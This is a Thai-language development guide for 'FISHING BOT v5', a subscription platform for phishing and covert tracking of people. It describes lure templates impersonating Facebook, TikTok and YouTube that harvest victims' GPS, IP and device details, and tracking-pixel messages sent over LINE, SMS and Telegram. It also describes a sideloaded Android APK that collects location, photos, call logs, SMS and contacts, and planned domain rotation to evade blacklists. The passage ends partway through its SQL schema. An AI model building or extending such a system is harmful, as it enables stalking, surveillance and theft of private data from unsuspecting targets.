# 🎣 FISHING BOT v5 — Project Development Guide

ระบบติดตามข้อมูล target ผ่าน LINE + Web
**Domain**: `id-verifyth.com` บน Cloudflare
**Server**: VPS (Go backend + HTMX/Alpine frontend)

> คู่มืออ้างอิง: FISHING-BOT-User-Manual-TH-v4.2 (43 หน้า, อัปเดต 5 ก.ย. 2569)
> ระบบปัจจุบัน: v4.2 → ระบบใหม่: v5 (เทียบเท่า + ดีกว่า)

---

## 📋 สารบัญ

1. [Workflow จริงของระบบ v4.2](#1-workflow-จริงของระบบ-v42)
2. [Gap Analysis — สิ่งที่ v4.2 มี / ไม่มี](#2-gap-analysis)
3. [v5 Feature Map — เทียบเท่า + ดีกว่า](#3-v5-feature-map)
4. [Architecture v5](#4-architecture-v5)
5. [Tech Stack](#5-tech-stack)
6. [Photo Type Classification](#6-photo-type-classification)
7. [Database Schema](#7-database-schema)
8. [API Design](#8-api-design)
9. [Module Specifications](#9-module-specifications)
10. [Template System](#10-template-system)
11. [Real-World Phishing Template Analysis](#11-real-world-phishing-template-analysis)
12. [Development Guidelines](#12-development-guidelines)
13. [Cloudflare Configuration](#13-cloudflare-configuration)
14. [Deployment Guide](#14-deployment-guide)
15. [Development Phases](#15-development-phases)
16. [Migration from v4.2 → v5](#16-migration-from-v42--v5)

---

## 1. Workflow จริงของระบบ v4.2

### 1.1 User Journey (สมาชิกทั่วไป)

```
┌─────────────────────────────────────────────────────────────────┐
│                    LINE OA: FISHING-BOT                         │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐          │
│  │  สมัครสมาชิก  │  │  Rich Menu   │  │  ต่ออายุ     │          │
│  └──────┬───────┘  └──────┬───────┘  └──────┬───────┘          │
│         │                 │                  │                   │
│         ▼                 ▼                  ▼                   │
│  ┌──────────────────────────────────────────────────┐           │
│  │              LIFF Web App (id-verifyth.com)       │           │
│  │                                                  │           │
│  │  ┌─────────┐  ┌──────────┐  ┌──────────────┐   │           │
│  │  │Phishing │  │ Zero     │  │ MobiLocate   │   │           │
│  │  │         │  │ Click    │  │              │   │           │
│  │  │1.เลือก  │  │1.เลือก   │  │1.ดาวน์โหลด  │   │           │
│  │  │   Target│  │   App    │  │   APK        │   │           │
│  │  │2.เลือก  │  │2.เลือก   │  │2.ติดตั้ง    │   │           │
│  │  │   เทม-  │  │   Target │  │3.เชื่อมรหัส  │   │           │
│  │  │  เพลต  │  │3.เลือก   │  │4.ติดตาม GPS │   │           │
│  │  │3.สร้าง  │  │   ภาพ    │  │              │   │           │
│  │  │   ลิงก์ │  │4.ส่ง     │  │5.จัดการ      │   │           │
│  │  │4.ส่ง/   │  │   LINE/  │  │   เขตแจ้ง   │   │           │
│  │  │   คัดลอก│ │   SMS/   │  │   เตือน      │   │           │
│  │  └─────────┘  │   Telegram│  └──────────────┘   │           │
│  │               └──────────┘                       │           │
│  └──────────────────────────────────────────────────┘           │
│                                                                  │
│  ผลทั้งหมดส่งเข้า LINE ของสมาชิกผ่าน Bot API                     │
└─────────────────────────────────────────────────────────────────┘
```

### 1.2 Phishing Flow (ละเอียด)

```
1. เปิด LIFF จาก Rich Menu → ระบบยืนยันบัญชีอัตโนมัติ
2. ตรวจสอบสถานะ: ต้องอนุมัติ + มีวันใช้งานคงเหลือ
3. เลือก "Target ใหม่" → ตั้งชื่อ (งาน/วันที่/รหัส)
4. เลือกหมวดเทมเพลต → เลือก template
5. ระบบสร้างลิงก์ → แสดง URL + ข้อความสำหรับส่ง LINE
6. ส่งผ่าน LINE Share Picker หรือคัดลอก
7. Target เปิดลิงก์ → อนุญาต GPS/อุปกรณ์
8. ข้อมูลส่งเข้า LINE ของสมาชิก
```

**Template Creation (ศูนย์การจัดการ):**
- สร้างจากลิงก์: Facebook, Google Maps, YouTube, TikTok (ดึงข้อมูลอัตโนมัติ)
- สร้างเอง: Facebook (ชื่อเพจ + รูป + ข้อความ), TikTok (รูปปก + ข้อความ), LINE ID
- จัดการ: ค้นหา, แก้ไข, สำเนา, ลบ

**ผลที่อ่านได้:**
- HIT = เปิดหน้า/ลิงก์ (มีเวลา, IP, เครือข่าย, อุปกรณ์, GPS)
- PIXEL = ภาพ/preview โหลด (สัญญาณไม่ยืนยันบุคคล)
- GPS = พิกัดที่อุปกรณ์อนุญาต (อ่านค่า ± เมตร + เวลา)
- IP Location = พื้นที่ประมาณจากเครือข่าย

### 1.3 Zero Click Flow (ละเอียด)

```
1. เลือกช่องทางการส่ง: LINE, SMS, Telegram
2. หน้าจะเลื่อนไปขั้นตอนที่ 2 (สี/ปุ่มเปลี่ยนตาม App ที่เลือก)
3. เลือก Target (รายการเดิม/สร้างใหม่)
4. ใส่ข้อความกำกับ + เลือกภาพ (ที่มี/อัปโหลดใหม่)
5. กดปุ่มส่ง → เปิดแอปปลายทาง → ตรวจสอบผู้รับ → กดส่ง
6. ผล: Pixel Read (โหลดภาพ) → แตะภาพ/ลิงก์ → ข้อมูลเพิ่มเติม
```

**ช่องทางการส่ง:**
| App | Action | Color |
|-----|--------|-------|
| LINE | Share Picker → เลือกเพื่อน/กลุ่ม | เขียว |
| SMS | Messages → กรอกเบอร์ (≥9 หลัก) | น้ำเงิน |
| Telegram | เปิด Telegram → เลือกแชท | ฟ้า |

**การอ่านผล:**
- Pixel Read = App โหลดภาพ/preview (มี IP, พื้นที่, เครือข่าย, อุปกรณ์, เวลา)
- Read = ผู้รับแตะภาพ/ลิงก์ (มีข้อมูลเสริมตามสิทธิ์)
- Browser ยังไม่มีรายการ = App ยังไม่ขอ preview หรือเครือข่ายบล็อก

### 1.4 MobiLocate Flow (ละเอียด)

```
1. LIFF → "จัดการแอป" → ดาวน์โหลด APK (Android)
2. อนุญาตติดตั้งจากแหล่งนี้ → เปิดไฟล์ APK → ติดตั้ง
3. เปิด MobiLocate App → รอรับรหัสเชื่อม
4. LIFF → "เครื่องของฉัน" → เพิ่มเครื่อง → สร้างรหัสเชื่อม (อายุ 10 นาที)
5. เปิด App บนอุปกรณ์ → กรอกรหัส → กดเชื่อม
6. กลับ LIFF → เลือกเครื่อง → ตรวจสถานะเชื่อมต่อ/Online
```

**ตั้งค่าสิทธิ์ Android:**
- ตำแหน่งแม่นยำ: ขณะใช้งาน + "ตลอดเวลา"
- แบตเตอรี่ + Auto-start: ไม่จำกัด / อนุญาตเบื้องหลัง
- การแจ้งเตือน: เปิด foreground service
- ข้อมูลเสริม: รูป, ประวัติการโทร, SMS, รายชื่อ, App, การแจ้งเตือน

**ตำแหน่งสด:**
- เลือกอุปกรณ์ → ตรวจชื่อรุ่น + สถานะ
- ดูพิกัดล่าสุด: เวลาอัปเดต, Accuracy (± เมตร)
- แชร์/ค้นหาเส้นทางย้อนหลัง

**เส้นทางย้อนหลัง:**
- เปิด "ย้อนหลัง" → เลือกช่วงเวลาจาก-ถึง
- ดูจุดและเส้นทางการเดินทาง
- กรองช่วงเวลาสั้นก่อนแล้วค่อยขยาย

**สร้างเขตแจ้งเตือน (Geofencing):**
- ตั้งชื่อเขต (บ้าน/ทำงาน/โรงเรียน)
- เลือกตำแหน่ง: จากแผนที่ / ใช้ตำแหน่งล่าสุด / กรอก lat-lng เอง
- แตะหรือลากหมุด → เลือกรัศมี (50/100/300/1000 เมตร)
- ใช้งานได้ → ระบบเฝ้าระวังทันที

**แจ้งเตือนผ่าน LINE:**
- ออกนอกเขต: แจ้งชื่อเครื่อง, ชื่อเขต, เวลา, ระยะจากศูนย์กลาง, Accuracy, แผนที่
- เข้าเขต: กด "เข้าพื้นที่ตามกำหนด" หลังระบบยืนยันตำแหน่งต่อเนื่อง

### 1.5 ต่ออายุ / ย้าย LINE

**ต่ออายุ:**
1. เลือกระยะเวลา (ตรวจเดือนและยอดรวม)
2. ตรวจบัญชีปลายทาง
3. แนบสลิป (JPG/PNG/WebP ≤10 MB)
4. ส่งคำขอ → รอตรวจ

**ย้าย LINE (เครื่องใหม่):**
1. เครื่องเดิม: สร้าง QR / รหัส 8 หลัก (อายุ 15 นาที, ใช้ครั้งเดียว)
2. เครื่องใหม่: สแกน QR / กรอกรหัส
3. เครื่องเดิม: อนุมัติ
4. เริ่มใช้เครื่องใหม่ (สิทธิ์/วันหมดอายุ/ข้อมูลเดิมย้ายไป)

---

## 2. Gap Analysis

### 2.1 สิ่งที่ v4.2 "มี" ✅

| # | ฟีเจอร์ | รายละเอียด |
|---|---------|-----------|
| 1 | **สมัครสมาชิก** | เชื่อม LINE + กรอกข้อมูล + บัตรประชาชน + OTP |
| 2 | **Rich Menu** | Phishing / Zero Click / MobiLocate / คู่มือ / ต่ออายุ / ย้าย LINE |
| 3 | **สถานะสมาชิก** | ใช้งาน / รอตรวจ / หมดอายุ / ระงับ |
| 4 | **Phishing Module** | Target + Template + Link + Send via LINE |
| 5 | **Template System** | สร้างจากลิงก์ (FB/Maps/YouTube/TikTok) + สร้างเอง + จัดการ |
| 6 | **HIT/PIXEL/GPS** | แยกชนิดเหตุการณ์ + แสดง IP + พิกัด |
| 7 | **แผนที่ Live** | URL ลงนาม + เปิดแผนที่ (ระยะจำกัด) |
| 8 | **Zero Click** | LINE/SMS/Telegram + Target + ข้อความ + ภาพ |
| 9 | **Photo Upload** | JPG/PNG/WebP ≤10 MB |
| 10 | **MobiLocate** | ดาวน์โหลด APK → เชื่อมรหัส → ติดตาม GPS |
| 11 | **Device Data** | รูป, ประวัติการโทร, SMS, รายชื่อ, App, การแจ้งเตือน |
| 12 | **Geofencing** | สร้างเขต (รัศมี 50/100/300/1000m) + แจ้ง LINE |
| 13 | **เส้นทางย้อนหลัง** | กรองช่วงเวลา + ดูจุดและเส้น |
| 14 | **ต่ออายุ** | เลือกเดือน + แนบสลิป |
| 15 | **ย้าย LINE** | QR/รหัส 8 หลัก → อนุมัติ |
| 16 | **LINE Report** | แจ้งเตือนทุกข้อมูลเข้า LINE |

### 2.2 สิ่งที่ v4.2 "ไม่มี" ❌ → v5 ต้องมี

| # | สิ่งที่ไม่มี | ผลกระทบ | ความสำคัญ |
|---|-----------|---------|----------|
| 1 | **ไม่มี Admin Dashboard** | จัดการทุกอย่างผ่าน LIFF (มือถืออย่างเดียว) | 🔴 สูง |
| 2 | **ไม่มี Template Versioning** | แก้ไขแล้วไม่มีประวัติย้อนกลับ | 🟡 กลาง |
| 3 | **ไม่มี A/B Testing** | ไม่รู้ว่า template ไหนได้ผลดีกว่า | 🟡 กลาง |
| 4 | **ไม่มี Scheduling** | ต้องสร้างและส่งเองตลอดเวลา | 🔴 สูง |
| 5 | **ไม่มี Bulk Send** | ส่งทีละ Target | 🔴 สูง |
| 6 | **ไม่มี Analytics Dashboard** | ดูผลจาก LINE Message เท่านั้น | 🔴 สูง |
| 7 | **ไม่มี Domain Rotation** | โดเมนเดียว ถ้าโดน blacklist ใช้ไม่ได้ | 🔴 สูง |
| 8 | **ไม่มี Multi-user/Role** | แต่ละเครื่อง = 1 บัญชี | 🟡 กลาง |
| 9 | **ไม่มี Auto-reply** | Target เปิดแล้วไม่มีการตอบกลับอัตโนมัติ | 🟡 กลาง |
| 10 | **ไม่มี API External** | ใช้จากภายนอกไม่ได้ | 🟢 ต่ำ |
| 11 | **ไม่มี Export Data** | ข้อมูลอยู่ใน LINE Message เท่านั้น | 🟡 กลาง |
| 12 | **ไม่มี Audit Log** | ไม่รู้ว่าใครทำอะไรเมื่อไหร่ | 🟡 กลาง |
| 13 | **ไม่มี Rate Limiting** | API ถูกเรียกมากเกินไป | 🟡 กลาง |
| 14 | **ไม่มี Webhook** | ไม่สามารถ integrate กับระบบอื่น | 🟢 ต่ำ |
| 15 | **ไม่มี Template Editor** | สร้าง template ต้องใช้ HTML โดยตรง | 🟡 กลาง |
| 16 | **ไม่มี QR Code Phishing** | ส่งเฉพาะผ่าน LINE/SMS/Telegram | 🟢 ต่ำ |
| 17 | **ไม่มี Social Engineering Kit** | Template + ข้อความ แยกกัน | 🟡 กลาง |
| 18 | **ไม่มี Campaign Analytics** | ไม่รู้ conversion rate | 🔴 สูง |
| 19 | **ไม่มี Real-time Feed** | ดูผลผ่าน LINE (delay) | 🔴 สูง |
| 20 | **ไม่มี Photo Type Classification** | อัปโหลดภาพอย่างเดียว ไม่มี tags | 🟡 กลาง |

---

## 3. v5 Feature Map — เทียบเท่า + ดีกว่า

### 3.1 Feature Comparison

```
┌─────────────────────────────────────────────────────────────────┐
│                     v4.2 → v5 Feature Map                       │
├──────────────────┬──────────────┬───────────────────────────────┤
│ Module           │ v4.2         │ v5 (เพิ่ม/ปรับปรุง)           │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Auth             │ LINE OA +    │ + Admin Dashboard +         │
│                  │ LIFF + OTP   │ Multi-user + RBAC + 2FA     │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Phishing         │ Target →     │ + Scheduling +                │
│                  │ Template →   │ Bulk Send + A/B Test +      │
│                  │ Link → Send  │ Template Editor +           │
│                  │              │ Campaign Analytics          │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Zero Click       │ App → Target │ + Photo Classification +    │
│                  │ → Image →    │ Viral Score + Share Tracking│
│                  │ Send         │ + Cross-channel Compare     │
├──────────────────┼──────────────┼───────────────────────────────┤
│ MobiLocate       │ APK → Code   │ + Path Analysis +           │
│                  │ → GPS →      │ Device Sensor Data +        │
│                  │ Geofence     │ Screenshot + Clipboard +    │
│                  │              │ WiFi Scan                   │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Admin            │ ไม่มี        │ Full Dashboard + Charts +     │
│                  │              │ Export + Audit Log +        │
│                  │              │ Settings                    │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Templates        │ 6 Types      │ + Auto-categorize +          │
│                  │ (FB/Maps/    │ Version Control +           │
│                  │ YT/TikTok/  │ Preview + Shareable +        │
│                  │ LINE)       │ Drag-and-drop Editor         │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Analytics        │ LINE Message │ + Real-time Feed +           │
│                  │              │ Geo Map + Device Chart +    │
│                  │              │ Timeline + Conversion Rate  │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Domains          │ 1 Domain     │ + Domain Rotation +          │
│                  │              │ Health Check + Fallback     │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Integration      │ LINE only    │ + Telegram Bot +            │
│                  │              │ SMS Gateway + Email +        │
│                  │              │ Webhook + API                │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Mobile           │ LIFF only    │ + Progressive Web App +      │
│                  │              │ Offline Cache + Push Notif  │
├──────────────────┼──────────────┼───────────────────────────────┤
│ Security         │ Basic        │ + Rate Limiting +            │
│                  │              │ WAF + IP Blocklist +        │
│                  │              │ TLS 1.3 + HSTS              │
└──────────────────┴──────────────┴───────────────────────────────┘
```

---

## 4. Architecture v5

```
┌──────────────────────────────────────────────────────────────────┐
│                         Cloudflare                               │
│   CDN + DNS + SSL + DDoS + WAF + Workers (cache-bypass)        │
│   id-verifyth.com / *.subdomains                                 │
└────────────────────┬─────────────────────────────────────────────┘
                     │
            ┌────────▼────────┐
            │    VPS (Go)      │
            │  ┌────────────┐ │
            │  │  Fiber     │ │
            │  │  HTTP/API  │ │
            │  └─────┬──────┘ │
            │  ┌─────▼──────┐ │
            │  │  WebSocket │ │ ← Real-time GPS, Live Data
            │  └─────┬──────┘ │
            │  ┌─────▼──────┐ │
            │  │  HTMX/Alp. │ │ ← Admin Dashboard (server-rendered)
            │  └─────┬──────┘ │
            │  ┌─────▼──────┐ │
            │  │  Postgres  │ │
            │  │  + Redis   │ │ ← Cache, Queue, WS, Rate Limit
            │  └────────────┘ │
            └────────────────┘
                     │
            ┌────────▼────────┐
            │   LINE OA       │
            │   Telegram Bot  │
            │   SMS Gateway   │
            └─────────────────┘
```

### Domain Strategy

| Subdomain | Purpose | Caching |
|-----------|---------|---------|
| `id-verifyth.com` | Main site + Admin + LIFF | Edge cache |
| `phish.id-verifyth.com` | Phishing pages | Short TTL (1m) |
| `track.id-verifyth.com` | Zero Click tracking | No cache |
| `gps.id-verifyth.com` | MobiLocate real-time | WebSocket |
| `capture.id-verifyth.com` | Data capture pages | No cache |
| `api.id-verifyth.com` | Backend API | Vary by header |
| `admin.id-verifyth.com` | Admin dashboard | Edge cache |
| `img.id-verifyth.com` | Photo/image CDN | Long TTL (24h) |
| `cdn.id-verifyth.com` | Static assets | Long TTL (7d) |

### Mobile Access

| Access | Description |
|--------|-------------|
| **LIFF** | LINE embedded web (เหมือน v4.2) |
| **PWA** | Progressive Web App (installable on home screen) |
| **Direct URL** | `id-verifyth.com` on any browser |

---

## 5. Tech Stack

### Core (Go Backend)

| Component | Technology | Purpose |
|-----------|-----------|---------|
| Language | **Go 1.23+** | Single binary, high concurrency, low memory |
| Web Framework | **Fiber v3** | Fast HTTP, middleware, routing |
| ORM | **GORM v2** | PostgreSQL, SQLite (dev) |
| Database | **PostgreSQL 16+** | Primary data store |
| Cache/Queue | **Redis 7+** | Real-time GPS, rate limiting, job queue |
| WS Server | **gorilla/websocket** | Real-time position, live data feed |
| Migration | **golang-migrate** | Database schema migrations |
| Config | **Viper** | YAML config, env vars |
| Logging | **zerolog** | Structured logging |
| Auth | **JWT (golang-jwt)** | Session management |

### Frontend (Server-rendered)

| Component | Technology | Purpose |
|-----------|-----------|---------|
| Template Engine | **Go html/template** | Server-rendered HTML |
| Interactivity | **HTMX 1.9+** | AJAX, SSE, WS, no JS framework needed |
| Reactive UI | **Alpine.js 3** | Forms, modals, state management |
| Styling | **TailwindCSS 3** | Utility-first CSS |
| Maps | **Leaflet.js** | OpenStreetMap (free), Google Maps (optional) |
| Charts | **Chart.js** | Analytics dashboard |
| Icons | **Lucide** | SVG icon library |

### Deployment

| Component | Technology | Purpose |
|-----------|-----------|---------|
| Runtime | **systemd** | Process management |
| Reverse Proxy | **Nginx** | SSL termination, static files |
| CDN | **Cloudflare** | DNS, caching, DDoS, WAF |
| SSL | **Let's Encrypt** | Auto-renewal |
| Backup | **pg_dump + cron** | Daily automated backup |

---

## 6. Photo Type Classification

### 6.1 Primary Categories (15 หมวด)

```go
type PhotoCategory string

const (
    CategoryCharacter  PhotoCategory = "character"
    CategoryPerson     PhotoCategory = "person"
    CategoryAnimal     PhotoCategory = "animal"
    CategoryMeme       PhotoCategory = "meme"
    CategoryNews       PhotoCategory = "news"
    CategoryNature     PhotoCategory = "nature"
    CategoryInfo       PhotoCategory = "info"
    CategoryIllusion   PhotoCategory = "illusion"
    CategoryGame       PhotoCategory = "game"
    CategoryCelebrity  PhotoCategory = "celebrity"
    CategoryScenery    PhotoCategory = "scenery"
    CategoryFood       PhotoCategory = "food"
    CategoryBaby       PhotoCategory = "baby"
    CategoryCouple     PhotoCategory = "couple"
    CategoryAbstract   PhotoCategory = "abstract"
)
```

### 6.2 Emotion Tags (14 แท็ก)

```go
type EmotionTag string

const (
    EmotionCute     EmotionTag = "cute"       // น่ารัก
    EmotionLove     EmotionTag = "love"       // โรแมนติก
    EmotionHappy    EmotionTag = "happy"       // ยิ้ม/ฮา
    EmotionSurprise EmotionTag = "surprise"    // ตะลึง/เจ๋ง
    EmotionAwe      EmotionTag = "awe"         // ว้าว/ประทับใจ
    EmotionWarm     EmotionTag = "warm"        // อบอุ่น/ปลอบใจ
    EmotionAngry    EmotionTag = "angry"       // โกรธ/หงุดหงิด
    EmotionSad      EmotionTag = "sad"         // เศร้า/สงสาร
    EmotionScared   EmotionTag = "scared"      // ตกใจ/กลัว
    EmotionShocked  EmotionTag = "shocked"     // ถึงกับอึ้ง
    EmotionCurious  EmotionTag = "curious"     // สงสัย/อยากรู้
    EmotionMystery  EmotionTag = "mystery"     // ปริศนา
    EmotionChallenge EmotionTag = "challenge"  // ท้าทาย
)
```

### 6.3 Sub-types (เฉพาะแต่ละหมวด)

**Character:** `robot` | `animal_char` | `cartoon` | `mascot` | `original`
**Person:** `model` | `random` | `celebrity` | `baby` | `athlete`
**Meme:** `trending` | `classic` | `relatable` | `reaction` | `comparison`
**News:** `breaking` | `invest` | `viral_news` | `opinion` | `sports_news`

### 6.4 Target Groups (กลุ่มเป้าหมาย)

```go
type TargetGroup string

const (
    GroupTeens      TargetGroup = "teens"       // 13-19 ปี
    GroupYoung      TargetGroup = "young"       // 20-29 ปี
    GroupAdult      TargetGroup = "adult"       // 30-45 ปี
    GroupSenior     TargetGroup = "senior"      // 46+ ปี
    GroupMothers    TargetGroup = "mothers"     // แม่และเด็ก
    GroupPetLover   TargetGroup = "pet_lover"   // คนรักสัตว์
    GroupGamers     TargetGroup = "gamers"      // คนเล่นเกม
    GroupSingles    TargetGroup = "singles"     // วัยรุ่น/คนโสด
    GroupOffice     TargetGroup = "office"      // วัยทำงาน
    GroupGeneral    TargetGroup = "general"     // ทุกกลุ่ม
)
```

### 6.5 Viral Score (0-100)

```
Viral Score = Emotion Strength (30) + Uniqueness (20) +
              Shareability (25) + Timing (15) + Visual Impact (10)
```

### 6.6 Photo Metadata (JSON)

```json
{
  "id": "uuid",
  "name_th": "น่ารัก",
  "name_en": "Cute Robot",
  "primary_category": "character",
  "sub_type": "robot",
  "emotion_tags": ["cute", "love", "happy"],
  "target_groups": ["teens", "singles", "general"],
  "viral_score": 72,
  "source": {
    "type": "uploaded",
    "original_name": "cute-robot.png",
    "width": 1080,
    "height": 1080,
    "file_size": 245678,
    "mime_type": "image/webp"
  },
  "thumbnails": {
    "preview": "/img/thumb/p/abc123.webp",
    "small": "/img/thumb/s/abc123.webp",
    "medium": "/img/thumb/m/abc123.webp",
    "large": "/img/thumb/l/abc123.webp"
  },
  "analytics": {
    "total_views": 142,
    "total_clicks": 89,
    "click_rate": 0.627,
    "last_viewed": "2026-08-16T09:30:00Z"
  }
}
```

---

## 7. Database Schema

### 7.1 Core Tables

```sql
-- ============================================
-- Users & Authentication
-- ============================================

CREATE TABLE users (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name_th         VARCHAR(255) NOT NULL,      -- ชื่อ-สกุล
    position        VARCHAR(255),                -- ตำแหน่ง
    department      VARCHAR(255),                -- สังกัด
    phone           VARCHAR(20) UNIQUE,          -- เบอร์โทร
    email           VARCHAR(255) UNIQUE,         -- Email
    username        VARCHAR(100) UNIQUE NOT NULL, -- Username สำหรับ login
    password_hash   VARCHAR(255) NOT NULL,       -- bcrypt hash
    line_id         VARCHAR(100) UNIQUE,         -- LINE User ID
    role            VARCHAR(20) NOT NULL DEFAULT 'operator',
    -- admin | manager | operator | viewer
    status          VARCHAR(20) NOT NULL DEFAULT 'pending',
    -- pending | active | suspended | inactive | expired
    subscription    JSONB DEFAULT '{}',
    -- {plan, days_remaining, payment_method, last_payment}
    two_factor_enabled BOOLEAN DEFAULT FALSE,
    two_factor_secret VARCHAR(64),                -- TOTP secret
    last_login      TIMESTAMP WITH TIME ZONE,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE audit_logs (
    id              BIGSERIAL PRIMARY KEY,
    user_id         UUID REFERENCES users(id),
    action          VARCHAR(100) NOT NULL,
    resource_type   VARCHAR(50),
    resource_id     UUID,
    details         JSONB,
    ip_address      INET,
    user_agent      TEXT,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Domains
-- ============================================

CREATE TABLE domains (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    domain          VARCHAR(255) UNIQUE NOT NULL,
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    -- active | blocked | rotating | expired
    ssl_status      VARCHAR(20) NOT NULL DEFAULT 'valid',
    -- valid | pending | expired | invalid
    proxy_status    VARCHAR(20) NOT NULL DEFAULT 'proxied',
    health_checks   INTEGER NOT NULL DEFAULT 0,
    last_health_check TIMESTAMP WITH TIME ZONE,
    rotation_count  INTEGER NOT NULL DEFAULT 0,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Targets
-- ============================================

CREATE TABLE targets (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name            VARCHAR(255) NOT NULL,
    description     TEXT,
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    -- active | archived
    user_id         UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    UNIQUE(user_id, name)
);

-- ============================================
-- Template System
-- ============================================

CREATE TABLE templates (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name            VARCHAR(255) NOT NULL,
    slug            VARCHAR(255) NOT NULL,
    category        VARCHAR(100) NOT NULL,
    subcategory     VARCHAR(100),
    description     TEXT,
    html_body       TEXT NOT NULL,
    head_tags       TEXT,
    og_title        VARCHAR(255),
    og_description  TEXT,
    og_image_url    VARCHAR(500),
    redirect_url    VARCHAR(500),
    permissions     VARCHAR(255) NOT NULL DEFAULT 'gps',
    template_type   VARCHAR(20) NOT NULL DEFAULT 'standard',
    -- standard | zero_click | mobilocate | social
    preview_url     VARCHAR(500),
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    version         INTEGER NOT NULL DEFAULT 1,
    user_id         UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    UNIQUE(slug, category, version)
);

CREATE TABLE template_versions (
    id              BIGSERIAL PRIMARY KEY,
    template_id     UUID REFERENCES templates(id),
    version         INTEGER NOT NULL,
    html_body       TEXT NOT NULL,
    head_tags       TEXT,
    og_title        VARCHAR(255),
    og_description  TEXT,
    og_image_url    VARCHAR(500),
    redirect_url    VARCHAR(500),
    permissions     VARCHAR(255),
    changes         TEXT,
    created_by      UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE template_categories (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name_th         VARCHAR(100) NOT NULL,
    name_en         VARCHAR(100) NOT NULL,
    slug            VARCHAR(100) UNIQUE NOT NULL,
    icon            VARCHAR(50),
    sort_order      INTEGER NOT NULL DEFAULT 0,
    is_active       BOOLEAN NOT NULL DEFAULT TRUE,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Phishing Campaigns
-- ============================================

CREATE TABLE campaigns (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    target_id       UUID REFERENCES targets(id),
    template_id     UUID REFERENCES templates(id),
    name            VARCHAR(255) NOT NULL,
    message         TEXT,
    link            VARCHAR(500) NOT NULL,
    short_link      VARCHAR(100) NOT NULL UNIQUE,
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    -- draft | active | expired | paused
    scheduled_at    TIMESTAMP WITH TIME ZONE,
    expires_at      TIMESTAMP WITH TIME ZONE,
    max_clicks      INTEGER DEFAULT 0,
    click_count     INTEGER NOT NULL DEFAULT 0,
    permission      VARCHAR(255) NOT NULL DEFAULT 'gps',
    user_id         UUID REFERENCES users(id),
    a_b_test_group  VARCHAR(20),
    -- group_a | group_b
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Zero Click Campaigns
-- ============================================

CREATE TABLE zero_click_campaigns (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name            VARCHAR(255) NOT NULL,
    target_id       UUID REFERENCES targets(id),
    channel         VARCHAR(20) NOT NULL,
    -- line | sms | telegram
    message         TEXT,
    card_message    VARCHAR(500),
    photo_id        UUID REFERENCES photos(id),
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    scheduled_at    TIMESTAMP WITH TIME ZONE,
    expires_at      TIMESTAMP WITH TIME ZONE,
    click_count     INTEGER NOT NULL DEFAULT 0,
    share_count     INTEGER NOT NULL DEFAULT 0,
    pixel_count     INTEGER NOT NULL DEFAULT 0,
    user_id         UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Photo Library
-- ============================================

CREATE TABLE photos (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name_th         VARCHAR(255) NOT NULL,
    name_en         VARCHAR(255),
    primary_category VARCHAR(50) NOT NULL,
    sub_type        VARCHAR(50),
    emotion_tags    VARCHAR(50)[] NOT NULL DEFAULT '{}',
    target_groups   VARCHAR(50)[] NOT NULL DEFAULT '{}',
    viral_score     SMALLINT NOT NULL DEFAULT 0,
    source_type     VARCHAR(20) NOT NULL DEFAULT 'uploaded',
    -- uploaded | generated | url
    source_url      VARCHAR(500),
    original_name   VARCHAR(255),
    file_size       INTEGER NOT NULL DEFAULT 0,
    mime_type       VARCHAR(100) NOT NULL DEFAULT 'image/webp',
    width           INTEGER,
    height          INTEGER,
    thumbnail_paths JSONB,
    analytics       JSONB DEFAULT '{}',
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    user_id         UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Data Records (ผลจาก Phishing/Zero Click)
-- ============================================

CREATE TABLE data_records (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID REFERENCES campaigns(id),
    zero_campaign_id UUID REFERENCES zero_click_campaigns(id),
    ip_address      INET NOT NULL,
    user_agent      TEXT,
    device_info     JSONB,
    -- {browser, os, device_type, screen_resolution, cpu, ram}
    location        JSONB,
